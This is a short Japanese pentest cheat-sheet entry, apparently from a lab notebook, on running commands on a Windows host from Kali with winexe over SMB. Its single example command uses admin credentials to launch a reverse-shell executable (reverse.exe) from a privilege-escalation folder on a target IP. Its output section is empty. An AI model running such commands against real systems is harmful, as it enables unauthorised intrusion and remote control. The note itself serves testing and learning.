# kaliでWindowsのリモートコマンド実行

## Message

``winexe`` を使用して Windows ホストに対してリモートコマンドを実行する。  
``-U`` で ``ユーザー%パスワード`` を指定し、``//IP`` で対象ホストを指定する。  
最後に実行したいコマンドや実行ファイルパスを指定する。  
SMB（TCP 445）経由でコマンドを実行するため、認証情報と共有アクセスが必要。  
権限昇格検証やリモート実行の確認で使用する。

## Command

```bash batch
winexe -U admin%password123 //10.48.190.217 'C:\privesc\reverse.exe'
```

## Result

```bash stdout

```

## Tag

{none}
